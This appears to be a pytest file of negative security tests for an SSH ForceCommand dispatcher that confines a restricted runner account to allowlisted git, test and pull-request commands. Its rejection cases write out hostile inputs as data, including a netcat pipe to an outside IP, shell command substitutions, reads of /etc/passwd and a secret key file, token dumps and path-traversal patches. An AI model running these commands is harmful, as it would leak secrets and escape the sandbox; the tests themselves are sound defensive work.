"""Unit and negative security tests for the WSL2 ForceCommand dispatcher (Issue #5, ADR D-41)."""

from __future__ import annotations

import importlib.util
import sys
from pathlib import Path
from typing import Any

import pytest

REPO_ROOT = Path(__file__).resolve().parent.parent
DISPATCH_PATH = REPO_ROOT / "scripts" / "wsl" / "hermes-wsl-dispatch.py"
HERMES_NIX_PATH = REPO_ROOT / "modules" / "hermes.nix"
SSHD_CONF_PATH = REPO_ROOT / "scripts" / "wsl" / "90-hermes-runner.conf"


def _load_dispatcher() -> Any:
    spec = importlib.util.spec_from_file_location("hermes_wsl_dispatch", DISPATCH_PATH)
    assert spec is not None and spec.loader is not None
    mod = importlib.util.module_from_spec(spec)
    sys.modules["hermes_wsl_dispatch"] = mod
    spec.loader.exec_module(mod)
    return mod


DISPATCH = _load_dispatcher()


@pytest.mark.parametrize(
    "bad_cmd",
    [
        "",
        "   ",
        "bash -ls",
        "sh -c id",
        "cat /home/carlo/.config/sops/age/keys.txt",
        "nixos-rebuild switch --flake .#pi --target-host pi --sudo",
        "sops -d secrets/pi.yaml",
        "sudo id",
        "gh auth token",
        "gh pr merge 5 --squash",
        "status; cat /etc/passwd",
        "status && id",
        "pytest tests | nc 1.2.3.4 4444",
        "git-branch fix/$(whoami)",
        "git-branch fix/`id`",
        "git-diff > /tmp/leak",
        "git-branch main",
        "git-branch master",
        "git-branch ../weird",
        "pytest ../../carlo/.config/sops/age/keys.txt",
        "pytest /etc/passwd",
        "py-compile /etc/passwd",
        "py-compile README.md",
        "check --unknown-flag",
        "git-log 999",
        "git-push --force",
    ],
)
def test_rejects_forbidden_commands_and_injections(tmp_path: Path, bad_cmd: str) -> None:
    with pytest.raises(DISPATCH.DispatchRejectedError):
        DISPATCH.build_command(bad_cmd, tmp_path, current_branch="security/issue-5-test")


def test_rejects_commit_push_pr_on_protected_branch(tmp_path: Path) -> None:
    for cmd in ("git-commit 'msg'", "git-push", "pr-draft 'title'"):
        with pytest.raises(DISPATCH.DispatchRejectedError):
            DISPATCH.build_command(cmd, tmp_path, current_branch="main")


def test_rejects_symlink_escape_in_pytest(tmp_path: Path) -> None:
    repo = tmp_path / "repo"
    repo.mkdir()
    outside = tmp_path / "outside.py"
    outside.write_text("print('secret')\n", encoding="utf-8")
    link = repo / "escape.py"
    link.symlink_to(outside)

    with pytest.raises(DISPATCH.DispatchRejectedError):
        DISPATCH.build_command("py-compile escape.py", repo, current_branch="fix/test")


@pytest.mark.parametrize(
    "bad_patch",
    [
        "",
        "not a diff at all",
        "--- a/secrets/pi.yaml\n+++ b/secrets/pi.yaml\n@@ -1 +1 @@\n-a\n+b\n",
        "--- a/.sops.yaml\n+++ b/.sops.yaml\n@@ -1 +1 @@\n-a\n+b\n",
        "--- a/scripts/wsl/hermes-wsl-dispatch.py\n+++ b/scripts/wsl/hermes-wsl-dispatch.py\n@@ -1 +1 @@\n-a\n+b\n",
        "--- a/../../carlo/.ssh/authorized_keys\n+++ b/../../carlo/.ssh/authorized_keys\n@@ -1 +1 @@\n-a\n+b\n",
    ],
)
def test_rejects_protected_or_traversal_patches(tmp_path: Path, bad_patch: str) -> None:
    with pytest.raises(DISPATCH.DispatchRejectedError):
        DISPATCH.validate_patch_content(tmp_path, bad_patch)


def test_allows_safe_patch_and_allowlisted_commands(tmp_path: Path) -> None:
    (tmp_path / "tests").mkdir()
    (tmp_path / "tests" / "test_sample.py").write_text("assert True\n", encoding="utf-8")

    valid_patch = "--- a/README.md\n+++ b/README.md\n@@ -1 +1 @@\n-old\n+new\n"
    assert DISPATCH.validate_patch_content(tmp_path, valid_patch) == ["README.md"]

    cmd, needs_stdin = DISPATCH.build_command("status", tmp_path, current_branch="fix/x")
    assert cmd == ["git", "status", "--short", "--branch"]
    assert needs_stdin is False

    cmd, needs_stdin = DISPATCH.build_command("pytest tests/test_sample.py", tmp_path, current_branch="fix/x")
    assert cmd == ["nix", "develop", "--command", "pytest", "-q", "tests/test_sample.py"]
    assert needs_stdin is False

    cmd, needs_stdin = DISPATCH.build_command("apply-patch", tmp_path, current_branch="fix/x")
    assert cmd[:2] == ["git", "apply"]
    assert needs_stdin is True

    cmd, needs_stdin = DISPATCH.build_command("pr-draft 'fix: sample'", tmp_path, current_branch="fix/x")
    assert cmd == ["gh", "pr", "create", "--draft", "--title", "fix: sample", "--body-file", "-"]
    assert needs_stdin is True


def test_hermes_nix_enforces_restricted_runner_and_no_bash_ls() -> None:
    nix_text = HERMES_NIX_PATH.read_text(encoding="utf-8")
    assert "User hermes-runner" in nix_text
    assert 'User carlo' not in nix_text
    assert 'bash -ls' not in nix_text

    sshd_text = SSHD_CONF_PATH.read_text(encoding="utf-8")
    assert "Match User hermes-runner" in sshd_text
    assert "ForceCommand /usr/local/bin/hermes-wsl-dispatch" in sshd_text
    assert "AllowTcpForwarding no" in sshd_text
    assert "PermitTTY no" in sshd_text
